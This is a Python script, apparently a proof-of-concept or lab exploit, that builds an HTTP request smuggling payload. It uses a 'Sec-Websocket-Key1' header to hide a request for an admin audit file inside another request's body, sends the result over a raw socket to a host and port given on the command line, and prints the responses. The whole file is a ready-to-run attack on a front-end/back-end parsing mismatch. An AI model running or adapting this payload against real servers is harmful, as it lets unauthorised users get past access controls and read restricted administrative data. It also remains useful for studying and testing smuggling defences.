import socket
import sys


def read_available(sock: socket.socket) -> bytes:
    sock.settimeout(1.0)
    chunks = []
    while True:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        chunks.append(chunk)
    return b"".join(chunks)


def parse_http_responses(data: bytes) -> list[tuple[str, bytes]]:
    responses = []
    rest = data
    while rest:
        head_end = rest.find(b"\r\n\r\n")
        if head_end == -1:
            break

        header_blob = rest[:head_end]
        body_start = head_end + 4
        lines = header_blob.decode("iso-8859-1", errors="replace").split("\r\n")
        status = lines[0]

        headers = {}
        for line in lines[1:]:
            if ":" not in line:
                continue
            key, value = line.split(":", 1)
            headers[key.strip().lower()] = value.strip()

        content_length = int(headers.get("content-length", "0"), 10)
        body_end = body_start + content_length
        if len(rest) < body_end:
            break

        body = rest[body_start:body_end]
        responses.append((status, body))
        rest = rest[body_end:]

    return responses


def build_payload(host: str) -> bytes:
    visible_second_request = (
        f"GET / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"\r\n"
    ).encode()

    smuggled_request = (
        f"GET /admin/audits/latest.txt HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Length: {len(visible_second_request)}\r\n"
        f"\r\n"
    ).encode()

    visible_first_request = (
        f"GET / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Length: {8 + len(smuggled_request)}\r\n"
        f"Sec-Websocket-Key1: x\r\n"
        f"\r\n"
    ).encode()

    return visible_first_request + b"xxxxxxxx" + smuggled_request + visible_second_request


def main() -> None:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 8080
    http_host = sys.argv[3] if len(sys.argv) > 3 else "legacy.local"

    payload = build_payload(http_host)

    with socket.create_connection((host, port)) as sock:
        sock.sendall(payload)
        data = read_available(sock)

    for idx, (status, body) in enumerate(parse_http_responses(data), start=1):
        print(f"[{idx}] {status}")
        print(body.decode("utf-8", errors="replace").strip())
        print()


if __name__ == "__main__":
    main()
